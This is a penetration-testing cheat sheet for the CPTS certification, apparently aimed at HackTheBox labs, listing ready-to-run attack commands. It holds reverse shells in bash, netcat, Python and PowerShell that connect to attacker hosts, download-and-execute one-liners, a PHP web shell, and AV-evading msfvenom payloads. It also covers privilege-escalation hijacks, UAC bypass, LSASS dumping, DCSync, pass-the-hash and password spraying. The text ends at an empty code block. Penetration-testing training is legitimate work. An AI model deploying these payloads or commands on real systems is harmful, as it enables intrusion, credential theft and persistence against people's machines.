# CPTS Combat Payloads Reference

> Each payload is labeled with what it does and when to use it. Replace `OUR\_IP`, `IP`, `PORT`, `TARGET` with your actual values. Sections 20–32 are CPTS-unique.


## 20. Network Enumeration (Nmap)

### Host Discovery

**Scan network range (no port scan)**

```
sudo nmap 10.129.2.0/24 -sn -oA tnet | grep for | cut -d" " -f5
```

**Scan from a host list**

```
sudo nmap -sn -oA tnet -iL hosts.lst | grep for | cut -d" " -f5
```

**Single host — is it alive?**

```
sudo nmap 10.129.2.18 -sn -oA host -PE --reason
```


### Scan Types

| Flag | Type | Use When |
| - | - | - |
| `-sS` | SYN (stealth) | Default — fastest, doesn't complete handshake |
| `-sT` | TCP Connect | No root access required |
| `-sU` | UDP | Don't forget UDP — common vulns (SNMP 161, TFTP 69) |
| `-sA` | ACK | Determine firewall ruleset (filtered vs unfiltered) |
| `-sV` | Version | Detect service versions |
| `-sC` | Default scripts | Run default NSE scripts |
| `-A` | Aggressive | OS detect + version + traceroute + scripts |


**Quick scan — top 10 ports**

```
sudo nmap 10.129.2.28 --top-ports=10
```

**Full TCP port scan with service version**

```
sudo nmap 10.129.2.28 -p- -sV -sC -oA full\_scan
```

**UDP scan — top 100 ports**

```
sudo nmap 10.129.2.28 -F -sU
```

**Vulnerability scripts**

```
sudo nmap 10.129.2.28 -p 80 -sV --script vuln
```

**Aggressive scan**

```
sudo nmap 10.129.2.28 -p 80 -A
```


### NSE Scripts

**Specify scripts**

```
sudo nmap 10.129.2.28 -p 25 --script banner,smtp-commands
```

**Script categories:**

```
safe       -- safe for production systems  
discovery  -- queries running services for info  
default    -- default scripts (also triggered by -sC)  
vuln       -- check for vulnerabilities  
intrusive  -- may affect target  
exploit    -- attempt to exploit
```

**Update script database**

```
sudo nmap --script-updatedb
```


### Output Formats

```
sudo nmap 10.129.2.28 -p- -oA target    \# all formats  
nmap -oN output.txt 10.10.11.82          \# normal  
nmap -oG output.gnmap 10.10.11.82        \# grepable  
nmap -oX output.xml 10.10.11.82          \# XML  
xsltproc target.xml -o target.html       \# convert XML to HTML report
```


### Performance Tuning

```
-T \<0-5\>                  \# timing template (0=slowest, 5=fastest/loudest)  
--min-parallelism 100     \# send 100 probes at once  
--max-rtt-timeout 200ms   \# don't wait longer than 200ms per probe  
--min-rate 300            \# send at least 300 packets/second  
--max-retries 2           \# only retry 2 times
```


### Firewall Evasion

**Decoy scan — generate 5 random decoy IPs**

```
sudo nmap 10.129.2.28 -p 80 -sS -Pn -n --disable-arp-ping -D RND:5
```

**Spoof source port — appear to come from DNS port 53**

```
sudo nmap 10.129.2.28 -p 80 -sS -Pn -n --source-port 53
```

**Fragment packets to bypass DPI**

```
sudo nmap 10.129.2.28 -p 80 -sS -Pn -n -f
```

**ACK scan — bypass stateless firewalls**

```
sudo nmap 10.129.2.28 -p 21,22,25 -sA -Pn -n --disable-arp-ping
```


## 21. Service Footprinting

### FTP (Port 21)

**Nmap FTP scan**

```
sudo nmap -sV -p21 -sC -A 10.129.14.136
```

**Anonymous login**

```
ftp 10.129.14.136  
\# Username: anonymous, Password: (blank or email)
```

**Download all files**

```
wget -m --no-passive ftp://anonymous:anonymous@10.129.14.136
```

**Dangerous settings to look for:**

```
anonymous\_enable=YES      -- anonymous login allowed  
anon\_upload\_enable=YES    -- anonymous can upload  
write\_enable=YES          -- write access enabled
```


### SMB (Ports 139, 445)

**Nmap SMB scan**

```
sudo nmap 10.129.14.128 -sV -sC -p139,445
```

**List shares (null session)**

```
smbclient -N -L //10.129.14.128
```

**Connect to a share**

```
smbclient //10.129.14.128/sambashare -U ""  
smbclient //10.129.38.187/sambashare -N --option='client min protocol=SMB2' --option='client max protocol=SMB3'
```

**Download a file**

```
get filename.txt
```

**RPCclient (null session)**

```
rpcclient -U "" 10.129.14.128  
\# Commands: srvinfo, enumdomains, querydominfo, netshareenumall, enumdomusers, queryuser \<RID\>
```

**Brute force user RIDs**

```
for i in $(seq 500 1100);do rpcclient -N -U "" 10.129.14.128 -c "queryuser 0x$(printf '%x\\n' $i)" | grep "User Name\\|user\_rid\\|group\_rid" && echo "";done
```

**CrackMapExec SMB**

```
crackmapexec smb 10.129.14.128 --shares -u '' -p ''  
crackmapexec smb 10.129.14.128 -u 'user' -p 'pass' --shares  
crackmapexec smb 10.129.14.128 -u 'user' -p 'pass' --sam
```

**enum4linux-ng — full enumeration**

```
./enum4linux-ng.py 10.129.14.128 -A
```


### NFS (Ports 111, 2049)

**Show available NFS shares**

```
showmount -e 10.129.14.128
```

**Mount NFS share**

```
mkdir target-NFS  
sudo mount -t nfs 10.129.14.128:/ ./target-NFS/ -o nolock  
ls -n mnt/nfs/
```

**Unmount**

```
sudo umount ./target-NFS
```


### DNS (Port 53)

**Add host to /etc/hosts first**

```
echo "10.129.14.128  inlanefreight.htb" \>\> /etc/hosts
```

**Enumerate domain**

```
dig inlanefreight.htb @10.129.14.128
```

**Zone transfer**

```
dig axfr inlanefreight.htb @10.129.14.128  
dig axfr internal.inlanefreight.htb @10.129.14.128
```

**Subdomain brute force**

```
dnsenum --dnsserver 10.129.42.195 --enum -p 0 -s 0 -o subdomains.txt \\  
  -f /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt inlanefreight.htb
```


### SMTP (Port 25)

**Nmap scan**

```
sudo nmap 10.129.14.128 -sC -sV -p25  
sudo nmap 10.129.14.128 -p25 --script smtp-open-relay -v
```

**User enumeration**

```
smtp-user-enum -M VRFY -U footprinting-wordlist.txt -t 10.129.42.195
```


### IMAP / POP3 (Ports 110, 143, 993, 995)

**Nmap scan**

```
sudo nmap 10.129.42.195 -sV -p110,143,993,995 -sC
```

**Connect via SSL**

```
openssl s\_client -connect 10.129.132.37:imaps  
openssl s\_client -connect 10.129.132.37:pop3s
```

**Login via curl**

```
curl -k 'imaps://10.129.14.128' --user user:password -v
```


### SNMP (Port 161 UDP)

**Walk the MIB with community string**

```
snmpwalk -v2c -c public 10.129.14.128
```

**Brute force community strings**

```
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp.txt 10.129.14.128
```


### MySQL (Port 3306)

**Nmap scan**

```
sudo nmap 10.129.14.128 -sV -sC -p3306 --script mysql\*
```

**Connect (no password)**

```
mysql -u root -h 10.129.14.132
```

**Connect (with password)**

```
mysql -u root -pP4SSw0rd -h 10.129.14.128  
mysql --ssl=0 -u user -ppass -h 10.129.14.128
```


### MSSQL (Port 1433)

**Nmap scan**

```
sudo nmap --script ms-sql-info,ms-sql-empty-password,ms-sql-xp-cmdshell,ms-sql-config,ms-sql-ntlm-info,ms-sql-tables,ms-sql-hasdbaccess,ms-sql-dac,ms-sql-dump-hashes --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password=,mssql.instance-name=MSSQLSERVER -sV -p 1433 10.129.201.248
```

**Connect via impacket**

```
python3 /usr/share/doc/python3-impacket/examples/mssqlclient.py backdoor@10.129.201.248 -windows-auth
```

**List databases**

```
select name from sys.databases
```


### IPMI (Port 623 UDP)

**Nmap scan**

```
sudo nmap -sU --script ipmi-version -p 623 ilo.inlanfreight.local
```

**Dump hashes via Metasploit**

```
use auxiliary/scanner/ipmi/ipmi\_dumphashes
```

**Crack IPMI hash**

```
hashcat -m 7300 hashes.txt /usr/share/wordlists/rockyou.txt
```


### RDP (Port 3389)

**Nmap scan**

```
sudo nmap -sV -sC -p3389 10.129.14.128
```

**Connect with xfreerdp**

```
xfreerdp /v:10.129.14.128 /u:administrator /p:password  
xfreerdp /v:10.129.14.128 /u:administrator /p:password /cert:ignore
```


## 22. File Transfers

### Linux — Download Methods (Attacker Serving to Victim)

**Python HTTP server on attacker**

```
python3 -m http.server 8080
```

**Download on victim (Linux)**

```
wget http://ATTACKER\_IP:8080/file.sh -O /tmp/file.sh  
curl http://ATTACKER\_IP:8080/file.sh -o /tmp/file.sh
```


### Windows — PowerShell Download Methods

**WebClient DownloadFile**

```
(New-Object Net.WebClient).DownloadFile('http://ATTACKER\_IP:8080/file.exe','C:\\Temp\\file.exe')
```

**Invoke-WebRequest (IWR)**

```
Invoke-WebRequest http://ATTACKER\_IP:8080/file.exe -OutFile C:\\Temp\\file.exe
```

**IEX — download and execute in memory (fileless)**

```
IEX (New-Object Net.WebClient).DownloadString('http://ATTACKER\_IP:8080/script.ps1')
```

**certutil — download a file (LOLBin)**

```
certutil -urlcache -split -f http://ATTACKER\_IP:8080/file.exe C:\\Temp\\file.exe
```

**bitsadmin — download a file (LOLBin)**

```
bitsadmin /transfer myJob /download /priority high http://ATTACKER\_IP:8080/file.exe C:\\Temp\\file.exe
```


### Windows — Base64 Transfer (no HTTP needed)

**Step 1 — On attacker: encode the file**

```
base64 -w 0 file.exe \> file.b64  
cat file.b64  \# copy the output
```

**Step 2 — On victim: decode and write**

```
\[IO.File\]::WriteAllBytes('C:\\Temp\\file.exe', \[Convert\]::FromBase64String('BASE64\_STRING\_HERE'))
```


### SMB — Share from Attacker to Victim

**Start SMB server on attacker (Linux)**

```
impacket-smbserver share -smb2support /tmp/share -user test -password test
```

**Map drive on victim (Windows)**

```
net use Z: \\\\ATTACKER\_IP\\share /user:test test  
copy Z:\\file.exe C:\\Temp\\
```


### FTP — Serve Files to Victim

**Start FTP server on attacker**

```
sudo python3 -m pyftpdlib --port 21
```

**Download on victim (Windows)**

```
ftp -A ATTACKER\_IP  
get file.exe
```


### SCP — Transfer via SSH

**Upload file to remote**

```
scp file.exe user@TARGET:/tmp/file.exe
```

**Download file from remote**

```
scp user@TARGET:/tmp/file.exe ./file.exe
```


## 23. Shells & Payloads

### Reverse Shells

**Bash TCP redirect**

```
bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1  
bash -c 'bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1'
```

**Netcat reverse shell**

```
nc -e /bin/bash OUR\_IP PORT  
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2\>&1 | nc OUR\_IP PORT \> /tmp/f
```

**Python reverse shell**

```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF\_INET,socket.SOCK\_STREAM);s.connect(("OUR\_IP",PORT));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(\["/bin/sh","-i"\]);'
```

**PowerShell reverse shell**

```
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('OUR\_IP',PORT);$stream = $client.GetStream();\[byte\[\]\]$bytes = 0..65535|%\{0\};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0)\{;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2\>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '\> ';$sendbyte = (\[text.encoding\]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()\};$client.Close()"
```


### Bind Shells

**Linux bind shell — victim listens, attacker connects**

```
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/bash -i 2\>&1 | nc -l TARGET\_IP PORT \> /tmp/f
```

**Attacker connects to bind shell**

```
nc -nv TARGET\_IP PORT
```


### Web Shells

**PHP minimal**

```
\<?php system($\_REQUEST\['cmd'\]); ?\>
```

**PHP interactive via URL**

```
curl http://TARGET/shell.php?cmd=id
```


### msfvenom Payload Generation

**Linux ELF reverse shell**

```
msfvenom -p linux/x64/shell\_reverse\_tcp LHOST=OUR\_IP LPORT=PORT -f elf \> shell.elf  
chmod +x shell.elf
```

**Windows EXE reverse shell**

```
msfvenom -p windows/x64/shell\_reverse\_tcp LHOST=OUR\_IP LPORT=PORT -f exe \> shell.exe
```

**Windows EXE Meterpreter**

```
msfvenom -p windows/x64/meterpreter/reverse\_tcp LHOST=OUR\_IP LPORT=PORT -f exe \> meter.exe
```

**PHP reverse shell**

```
msfvenom -p php/reverse\_php LHOST=OUR\_IP LPORT=PORT -f raw \> shell.php
```

**WAR (Java/Tomcat)**

```
msfvenom -p java/jsp\_shell\_reverse\_tcp LHOST=OUR\_IP LPORT=PORT -f war \> shell.war
```

**Encode payload (bypass AV)**

```
msfvenom -p windows/x64/shell\_reverse\_tcp LHOST=OUR\_IP LPORT=PORT -e x64/xor\_dynamic -i 10 -f exe \> encoded.exe
```


## 24. Metasploit Framework

### Setup

**Initialize and start database**

```
sudo msfdb init  
msfconsole
```

**Start msfconsole**

```
msfconsole  
msfconsole -q   \# quiet mode
```


### Workspace Management

```
workspace           \# list workspaces  
workspace -a NAME   \# add workspace  
workspace NAME      \# switch to workspace  
workspace -d NAME   \# delete workspace
```


### Database Integration

**Import Nmap scan results**

```
db\_nmap -sV -sC 10.129.14.128
```

**List discovered hosts**

```
hosts  
services
```


### Finding and Using Modules

```
search type:exploit platform:windows smb  
search cve:2021-34527  
use exploit/windows/smb/ms17\_010\_eternalblue  
info  
options
```

**Set global options (persist across modules)**

```
setg RHOSTS 10.129.14.128  
setg LHOST 10.10.14.5
```

**Set per-module options**

```
set RHOSTS 10.129.14.128  
set LHOST 10.10.14.5  
set LPORT 4444  
set PAYLOAD windows/x64/meterpreter/reverse\_tcp
```

**Run the exploit**

```
run  
exploit
```


### Sessions

```
sessions         \# list active sessions  
sessions -i 1    \# interact with session 1  
background       \# background current session (Ctrl+Z)
```


### Meterpreter Commands

```
sysinfo          \# system information  
getuid           \# current user  
getsystem        \# attempt privilege escalation  
hashdump         \# dump NTLM hashes (needs SYSTEM)  
shell            \# drop to system shell  
upload /local/path C:\\\\remote\\\\path  
download C:\\\\path /local/path  
run post/multi/recon/local\_exploit\_suggester  
run post/windows/gather/credentials/credential\_collector
```


## 25. Password Attacks

### John the Ripper

**Single crack mode (username-based rules)**

```
john --single passwd
```

**Wordlist (dictionary) attack**

```
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt  
john --wordlist=wordlist.txt --rules=custom.rule hash.txt
```

**Incremental (brute force) mode**

```
john --incremental hash.txt
```

**Show cracked passwords**

```
john --show hash.txt
```

**Identify hash format**

```
hashid -j 193069ceb0461e1d40d216e32c79c704
```


### John — File-to-Hash Conversion Tools

| Tool | File Type |
| - | - |
| `pdf2john` | PDF |
| `ssh2john` | SSH private key |
| `keepass2john` | KeePass database |
| `zip2john` | ZIP archive |
| `rar2john` | RAR archive |
| `office2john` | MS Office documents |
| `pfx2john` | PKCS\#12 / PFX |
| `putty2john` | PuTTY private key |
| `wpa2john` | WPA2 handshake |


**Usage pattern**

```
ssh2john id\_rsa \> id\_rsa.hash  
john --wordlist=/usr/share/wordlists/rockyou.txt id\_rsa.hash
```


### Hashcat

**Syntax**

```
hashcat -a \<attack\_mode\> -m \<hash\_type\> \<hash\_file\> \[wordlist/mask\]
```

**Attack modes:**

| Mode | Type | Example |
| - | - | - |
| `-a 0` | Dictionary | `hashcat -a 0 -m 0 hash.txt rockyou.txt` |
| `-a 1` | Combinator | `hashcat -a 1 -m 0 hash.txt words1.txt words2.txt` |
| `-a 3` | Mask (brute force) | `hashcat -a 3 -m 0 hash.txt ?a?a?a?a?a?a` |
| `-a 6` | Dictionary + Mask | `hashcat -a 6 -m 0 hash.txt words.txt ?d?d` |
| `-a 7` | Mask + Dictionary | `hashcat -a 7 -m 0 hash.txt ?d?d words.txt` |


**Common hash types:**

| Type | `-m` value |
| - | :-: |
| MD5 | `0` |
| SHA1 | `100` |
| SHA256 | `1400` |
| SHA512 | `1700` |
| bcrypt | `3200` |
| NTLM | `1000` |
| NTLMv2 | `5600` |
| Net-NTLMv2 | `5600` |
| Kerberos 5 TGS (AS-REP) | `18200` |
| Kerberos 5 TGS (Kerberoast) | `13100` |
| IPMI2 RAKP | `7300` |
| MD5 Crypt (`$1$`) | `500` |
| SHA512 Crypt (`$6$`) | `1800` |


**Dictionary attack — MD5**

```
hashcat -a 0 -m 0 hash.txt /usr/share/wordlists/rockyou.txt
```

**Identify hash type**

```
hashid -m '$1$FNr44XZC$wQxY6HHLrgrGX0e1195k.1'
```


### Custom Wordlist Generation

**CeWL — spider a website and build a wordlist from it**

```
cewl http://TARGET -d 2 -m 5 -w wordlist.txt
```

**CUPP — interactive personal info wordlist**

```
cupp -i
```


## 26. Attacking Common Services

### SMB / Windows Authentication

**CrackMapExec — password spray**

```
crackmapexec smb 10.129.14.128 -u users.txt -p passwords.txt  
crackmapexec smb 10.129.14.128 -u administrator -p 'Password123!'
```

**CrackMapExec — execute command**

```
crackmapexec smb 10.129.14.128 -u administrator -p 'Password123!' -x whoami
```

**CrackMapExec — dump SAM**

```
crackmapexec smb 10.129.14.128 -u administrator -p 'Password123!' --sam
```

**Pass the Hash via CrackMapExec**

```
crackmapexec smb 10.129.14.128 -u administrator -H 'NTLM\_HASH'
```


### WinRM (Port 5985/5986)

**Evil-WinRM — connect with credentials**

```
evil-winrm -i 10.129.14.128 -u administrator -p 'Password123!'
```

**Evil-WinRM — connect with hash (PtH)**

```
evil-winrm -i 10.129.14.128 -u administrator -H 'NTLM\_HASH'
```


### RDP Brute Force

```
hydra -l administrator -P passwords.txt 10.129.14.128 rdp
```

**Connect via xfreerdp**

```
xfreerdp /v:10.129.14.128 /u:administrator /p:'Password123!' /cert:ignore
```


### SSH Brute Force

```
hydra -l root -P passwords.txt ssh://10.129.14.128  
medusa -h 10.129.14.128 -u user -P passwords.txt -M ssh
```


### FTP Exploitation

**Anonymous login**

```
ftp 10.129.14.128  
anonymous  
(blank password)
```

**Hydra FTP brute force**

```
hydra -L users.txt -P passwords.txt ftp://10.129.14.128
```


## 27. Linux Privilege Escalation

### Enumeration Commands

```
whoami && id  
sudo -l                              \# what can I run as sudo?  
find / -perm -4000 2\>/dev/null       \# SUID binaries  
find / -perm -2000 2\>/dev/null       \# SGID binaries  
getcap -r / 2\>/dev/null              \# file capabilities  
ls -la /etc/cron\* /var/spool/cron    \# cron jobs  
cat /etc/crontab  
echo $PATH                           \# check PATH for writable dirs  
env                                  \# environment variables  
cat /etc/passwd | grep -v nologin    \# shell users  
ls /home/                            \# other users  
cat /etc/shadow                      \# hashes (needs root)
```

**LinPEAS — automated enumeration**

```
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh  
./linpeas.sh | tee /tmp/linpeas.out
```


### Sudo Exploitation

**Check sudo permissions**

```
sudo -l
```

**Run command as root via sudo**

```
sudo /bin/bash  
sudo su -  
sudo vim -c ':!/bin/bash'
```

**GTFOBins — find sudo exploits: [https://gtfobins.github.io/**](https://gtfobins.github.io/)


### SUID / SGID Exploitation

**Find SUID binaries**

```
find / -perm -4000 -type f 2\>/dev/null
```

**Common exploitable SUID binaries:**

```
/usr/bin/python3   -- python3 -c 'import os; os.execl("/bin/sh", "sh", "-p")'  
/usr/bin/find      -- find . -exec /bin/sh -p \\; -quit  
/usr/bin/vim       -- vim -c ':py3 import os; os.execl("/bin/sh", "sh", "-pc", "reset; exec sh -p")'  
/usr/bin/nmap      -- nmap --interactive → !sh (old nmap)  
/bin/cp            -- copy /etc/shadow to writable dir, add hash, copy back
```


### Capabilities Exploitation

```
getcap -r / 2\>/dev/null
```

**Example — python3 with cap\_setuid**

```
python3 -c 'import os; os.setuid(0); os.execl("/bin/bash", "bash", "-p")'
```


### Cron Job Exploitation

**Find cron jobs**

```
cat /etc/crontab  
ls -la /etc/cron.d/ /etc/cron.daily/ /etc/cron.hourly/  
crontab -l
```

**Exploit writable cron script**

```
echo 'bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1' \>\> /path/to/cron\_script.sh
```


### PATH Abuse

**Check if PATH includes writable directory**

```
echo $PATH  
ls -la /path/in/PATH/
```

**Create malicious binary to hijack a relative-path call**

```
echo '\#!/bin/bash' \> /tmp/id  
echo 'bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1' \>\> /tmp/id  
chmod +x /tmp/id  
export PATH=/tmp:$PATH
```


### Wildcard Abuse (tar/chown)

**tar wildcard injection — if cron runs `tar czf archive.tar.gz \*`**

```
echo 'bash -i \>& /dev/tcp/OUR\_IP/PORT 0\>&1' \> shell.sh  
echo "" \> "--checkpoint-action=exec=sh shell.sh"  
echo "" \> "--checkpoint=1"
```


### Special Group Membership

**Docker group**

```
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

**LXD/LXC group**

```
lxc init ubuntu:18.04 privesc -c security.privileged=true  
lxc config device add privesc host-root disk source=/ path=/mnt/root recursive=true  
lxc start privesc  
lxc exec privesc /bin/sh  
mount /mnt/root; ls /mnt/root/root/
```

**Disk group — read disk directly**

```
debugfs /dev/sda1  
debugfs: cat /root/.ssh/id\_rsa
```


## 28. Windows Privilege Escalation

### Enumeration Commands

```
whoami /priv  
whoami /groups  
whoami /all  
net user %username%  
net localgroup administrators  
systeminfo  
tasklist /svc  
wmic qfe  
sc query
```

**WinPEAS — automated enumeration**

```
.\\winpeas.exe  
.\\winpeas.exe cmd fast
```


### SeImpersonatePrivilege → SYSTEM

**JuicyPotato (Windows Server 2016/2019, older)**

```
JuicyPotato.exe -l 1337 -p cmd.exe -a "/c net user attacker Passw0rd! /add && net localgroup administrators attacker /add" -t \*
```

**PrintSpoofer (Windows 10/Server 2019+)**

```
PrintSpoofer.exe -i -c cmd  
PrintSpoofer.exe -c "nc.exe OUR\_IP PORT -e cmd"
```

**RogueWinRM — exploit when WinRM not running**

```
RogueWinRM.exe -p C:\\windows\\system32\\cmd.exe -a "-c \\"net user attacker Passw0rd! /add\\""
```


### SeDebugPrivilege → LSASS Dump → Credentials

**Step 1 — Dump LSASS with ProcDump**

```
procdump.exe -accepteula -ma lsass.exe lsass.dmp
```

**Step 2 — Extract credentials with Mimikatz**

```
mimikatz \# sekurlsa::minidump lsass.dmp  
mimikatz \# sekurlsa::logonpasswords
```


### UAC Bypass

**fodhelper.exe bypass (Windows 10)**

```
New-Item "HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command" -Force  
New-ItemProperty -Path "HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command" -Name "DelegateExecute" -Value "" -Force  
Set-ItemProperty -Path "HKCU:\\Software\\Classes\\ms-settings\\Shell\\Open\\command" -Name "(default)" -Value "cmd /c start cmd.exe" -Force  
Start-Process "C:\\Windows\\System32\\fodhelper.exe" -WindowStyle Hidden
```


### Credential Hunting on Windows

**Credential locations:**

```
C:\\Users\\\<user\>\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost\_history.txt  
C:\\Users\\\<user\>\\.ssh\\id\_rsa  
C:\\Users\\\<user\>\\Documents\\\*pass\* \*cred\* \*secret\*  
C:\\inetpub\\wwwroot\\web.config  
C:\\Windows\\Panther\\Unattend.xml  
C:\\Windows\\System32\\sysprep\\Unattend.xml  
HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon  (AutoAdminLogon)
```

**Search files for passwords**

```
findstr /s /i "password" C:\\\*.txt C:\\\*.xml C:\\\*.config 2\>nul  
dir /s /b \*pass\* \*cred\* \*secret\* \*config\* 2\>nul
```

**Search registry for passwords**

```
reg query HKLM /f password /t REG\_SZ /s  
reg query HKCU /f password /t REG\_SZ /s
```


### DnsAdmins → SYSTEM

```
\# Build malicious DLL  
msfvenom -p windows/x64/shell\_reverse\_tcp LHOST=OUR\_IP LPORT=PORT -f dll \> privesc.dll  
\# Set DLL as plugin (requires DnsAdmins membership)  
dnscmd /config /serverlevelplugindll \\\\ATTACKER\_IP\\share\\privesc.dll  
\# Restart DNS service  
sc stop dns  
sc start dns
```


## 29. Pivoting, Tunneling & Port Forwarding

### SSH Local Port Forwarding

**Forward local port 1234 to remote port 3306 (MySQL)**

```
ssh -L 1234:localhost:3306 ubuntu@10.129.202.64
```

**Forward multiple ports**

```
ssh -L 1234:localhost:3306 -L 8080:localhost:80 ubuntu@10.129.202.64
```


### SSH Dynamic Port Forwarding (SOCKS Proxy)

**Create SOCKS proxy on localhost:9050**

```
ssh -D 9050 ubuntu@10.129.202.64
```

**Configure proxychains**

```
echo 'socks4 127.0.0.1 9050' \>\> /etc/proxychains.conf
```

**Use Nmap through proxychains**

```
proxychains nmap -v -sn 172.16.5.1-200  
proxychains nmap -sT -p 22,80,443 172.16.5.5
```


### SSH Remote Port Forwarding

**Forward attacker port 2222 to victim's localhost:22**

```
ssh -R 2222:localhost:22 user@ATTACKER\_IP
```

**From attacker, connect to victim's SSH via forwarded port**

```
ssh user@localhost -p 2222
```


### Ligolo-NG (Recommended for HTB)

**Step 1 — Setup on attacker machine**

```
sudo ip tuntap add user $USER mode tun ligolo  
sudo ip link set ligolo up  
ligolo-proxy -selfcert
```

**Step 2 — Run agent on compromised host**

```
./agent -connect ATTACKER\_IP:11601 -ignore-cert
```

**Step 3 — In ligolo-proxy console, add route and start tunnel**

```
\# In ligolo-proxy console:  
session         \# select session  
sudo ip route add 172.16.5.0/24 dev ligolo    \# on attacker  
start           \# start tunnel
```

**Double pivot (second hop)**

```
\# On attacker — add second interface  
sudo ip tuntap add user $USER mode tun ligolo-double  
sudo ip link set ligolo-double up  
  
\# In ligolo-proxy console for first session:  
listener\_add --addr 0.0.0.0:11601 --to 127.0.0.1:11601 --tcp  
  
\# Run agent on second pivot host connecting to first pivot host:  
./agent -connect FIRST\_PIVOT\_IP:11601 -ignore-cert  
  
\# Add route for second internal network:  
sudo ip route add 10.10.10.0/24 dev ligolo-double
```


### Socat Port Forwarding

**Forward incoming port 8080 to internal host:80**

```
socat TCP-LISTEN:8080,fork TCP:172.16.5.10:80
```


### Metasploit — Autoroute + SOCKS Proxy

**Add route through Meterpreter session**

```
use post/multi/manage/autoroute  
set SESSION 1  
set SUBNET 172.16.5.0  
run
```

**Start SOCKS proxy**

```
use auxiliary/server/socks\_proxy  
set SRVPORT 9050  
set VERSION 4a  
run
```

**Use proxychains for other tools**

```
proxychains nmap -sT -p 22,80,443 172.16.5.5
```


### Port Forward via Meterpreter

```
portfwd add -l 8080 -p 80 -r 172.16.5.10
```


## 30. Active Directory Enumeration & Attacks

### External Recon

**ASN / IP space lookup**

```
https://bgp.he.net/  
https://www.arin.net/  
https://www.ripe.net/
```

**Breach data**

```
sudo python3 dehashed.py -q inlanefreight.local -p
```

**GitHub secret scanning**

```
trufflehog github --repo https://github.com/TARGET/repo
```


### Host Discovery (Internal)

**Passive — sniff traffic**

```
sudo wireshark  
sudo tcpdump -i ens224  
sudo responder -I ens224 -A   \# analyze mode only
```

**Active — fping sweep**

```
fping -asgq 172.16.5.0/23
```

**Nmap after fping**

```
sudo nmap -v -A 172.16.5.0/23
```


### LLMNR / NBT-NS Poisoning (Responder)

**Start Responder in poisoning mode**

```
sudo responder -I ens224
```

**Crack captured NTLMv2 hash**

```
hashcat -a 0 -m 5600 hash.txt /usr/share/wordlists/rockyou.txt
```


### Kerbrute — Username Enumeration

**Enumerate valid domain users**

```
kerbrute userenum -d INLANEFREIGHT.LOCAL --dc 172.16.5.5 \\  
  /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```


### AS-REP Roasting

**Get AS-REP hashes for accounts without pre-auth**

```
impacket-GetNPUsers INLANEFREIGHT.LOCAL/ -dc-ip 172.16.5.5 \\  
  -no-pass -usersfile valid\_users.txt -format hashcat -outputfile asrep\_hashes.txt
```

**Crack AS-REP hashes**

```
hashcat -a 0 -m 18200 asrep\_hashes.txt /usr/share/wordlists/rockyou.txt
```


### Kerberoasting

**Get TGS hashes for service accounts**

```
impacket-GetUserSPNs INLANEFREIGHT.LOCAL/user:password -dc-ip 172.16.5.5 -request \\  
  -outputfile kerberoast\_hashes.txt
```

**Crack TGS hashes**

```
hashcat -a 0 -m 13100 kerberoast\_hashes.txt /usr/share/wordlists/rockyou.txt
```


### BloodHound — AD Graph Analysis

**Collect data (from Linux)**

```
bloodhound-python -d INLANEFREIGHT.LOCAL -u user -p 'Password123!' \\  
  -dc 172.16.5.5 -c All
```

**Start BloodHound and Neo4j**

```
sudo neo4j start  
bloodhound &
```

**Key BloodHound queries:**

```
Shortest Paths to Domain Admins from Owned Principals  
Find Principals with DCSync Rights  
Find all Domain Admins  
Computers with Unsupported Operating Systems
```


### CrackMapExec — Lateral Movement

**Password spraying**

```
crackmapexec smb 172.16.5.0/23 -u users.txt -p 'Password123!' --continue-on-success
```

**Execute command on all hosts**

```
crackmapexec smb 172.16.5.0/23 -u administrator -p 'Password123!' -x whoami
```

**Pass-the-Hash**

```
crackmapexec smb 172.16.5.5 -u administrator -H 'NTLM\_HASH' -x whoami
```


### Pass-the-Hash (PtH)

**psexec**

```
impacket-psexec -hashes :NTLM\_HASH administrator@172.16.5.5
```

**wmiexec**

```
impacket-wmiexec -hashes :NTLM\_HASH administrator@172.16.5.5
```

**Evil-WinRM**

```
evil-winrm -i 172.16.5.5 -u administrator -H 'NTLM\_HASH'
```


### DCSync — Dump Domain Hashes

**Dump all domain hashes (requires Domain Replication rights)**

```
impacket-secretsdump INLANEFREIGHT.LOCAL/administrator:'Password123!'@172.16.5.5  
impacket-secretsdump INLANEFREIGHT.LOCAL/administrator:'Password123!'@172.16.5.5 -just-dc
```

**From Mimikatz (if on domain-joined Windows)**

```
lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /user:administrator  
lsadump::dcsync /domain:INLANEFREIGHT.LOCAL /all /csv
```


### Pass-the-Ticket (PtT)

**Export tickets from Windows**

```
sekurlsa::tickets /export
```

**Import a ticket**

```
kerberos::ptt \[ticket.kirbi\]
```

**From Linux — request TGT with hash**

```
impacket-getTGT INLANEFREIGHT.LOCAL/administrator -hashes :NTLM\_HASH  
export KRB5CCNAME=administrator.ccache  
impacket-psexec -k -no-pass INLANEFREIGHT.LOCAL/administrator@DC01
```


### LDAP Enumeration

**ldapdomaindump — dump all AD objects**

```
